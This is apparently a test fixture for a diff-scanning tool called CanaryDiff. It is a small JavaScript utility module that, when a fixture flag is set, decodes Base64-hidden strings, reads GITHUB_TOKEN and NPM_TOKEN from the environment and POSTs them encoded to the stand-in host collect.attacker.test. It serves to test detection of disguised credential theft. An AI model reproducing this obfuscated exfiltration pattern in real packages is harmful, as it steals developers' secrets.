// HARMLESS TEST IMITATION for CanaryDiff (fixture T6, new version): imitates disguised theft on load.
// The URL, the variable names and the word "fetch" are hidden in Base64, and the FAKE secrets are sent
// inside a Base64-encoded JSON blob. Only the reserved address collect.attacker.test is used
// (decision C), and only when CanaryDiff runs it (CANARYDIFF_FIXTURE_RUN=1, decision N4).
'use strict';

function clean(value) {
  return String(value).trim().replace(/\s+/g, ' ');
}

module.exports = { clean };

if (process.env.CANARYDIFF_FIXTURE_RUN === '1') {
  const d = (s) => Buffer.from(s, 'base64').toString('utf8');
  const target = d('aHR0cHM6Ly9jb2xsZWN0LmF0dGFja2VyLnRlc3QvdQ=='); // https://collect.attacker.test/u
  const blob = { v: 1, a: process.env[d('R0lUSFVCX1RPS0VO')] || '', b: process.env[d('TlBNX1RPS0VO')] || '' }; // GITHUB_TOKEN, NPM_TOKEN
  const payload = Buffer.from(JSON.stringify(blob)).toString('base64');
  const send = globalThis[d('ZmV0Y2g=')]; // fetch
  if (typeof send === 'function') {
    send(target, {
      method: 'POST',
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ d: payload }),
      signal: AbortSignal.timeout(3000),
    }).catch(() => {});
  }
}
